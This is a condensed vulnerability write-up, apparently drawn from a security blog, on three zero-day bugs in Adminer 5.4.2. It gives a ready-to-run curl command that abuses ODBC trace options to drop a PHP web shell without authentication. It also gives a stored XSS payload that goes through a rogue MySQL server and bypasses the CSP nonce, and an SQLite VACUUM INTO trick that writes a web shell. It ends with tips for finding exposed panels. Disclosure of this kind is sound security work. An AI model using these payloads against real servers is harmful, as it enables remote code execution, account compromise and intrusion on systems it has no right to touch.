---
title: "Three 0-Day Vulnerabilities in Adminer"
date: 2026-12-29
source: "https://blog.voorivex.team/three-0-day-vulnerabilities-in-adminer"
vuln: rce
tags: [adminer, rce, xss, sqlite, mssql, odbc, mysql, csp-nonce, zero-day]
---

# Three Adminer 5.4.2 0-days (source review)

Bug 1, pre-auth RCE (`pdo_sqlsrv`): DSN injection via `auth[server]` semicolons -> ODBC `TraceFile`/`TraceOn` writes raw `auth[username]` to writable webroot:
```bash
curl "http://target/adminer.php" -L -c - -d "auth[driver]=mssql" -d "auth[server]=127.0.0.1;TraceFile=shell.php;TraceOn=1" --data-urlencode "auth[username]=<?php system(\$_GET['c']); ?>" -d "auth[password]=x"
```
Bug 2, stored XSS via rogue MySQL server + CSP nonce bypass: handshake `server_info` goes through `preg_replace('~^(\d\.?\d).*~s', '\1', ...)` which returns input unchanged on no match, then into `script()` with valid nonce. Greeting version `1');alert(origin)//` yields `syntaxHighlighting('1');alert(origin)//', 'mysql');`. Login form has no CSRF token; auto-submit `auth[driver]=server`, `auth[server]=ATTACKER:3307`.
Bug 3, authenticated SQLite RCE: blocklist rejects `^ATTACH\b`, but SQLite 3.27+ `VACUUM INTO` writes DB to arbitrary path:
```sql
CREATE TABLE "<?php system($_GET['c']); ?>" (i int);
VACUUM INTO '/var/www/html/shell.php';
```
Discovery: read `adminer-5.4.2.php`; detect panel via `Adminer</title>` and common filenames; Bug 1 is CVE-2026-56705 fixed in 5.4.3.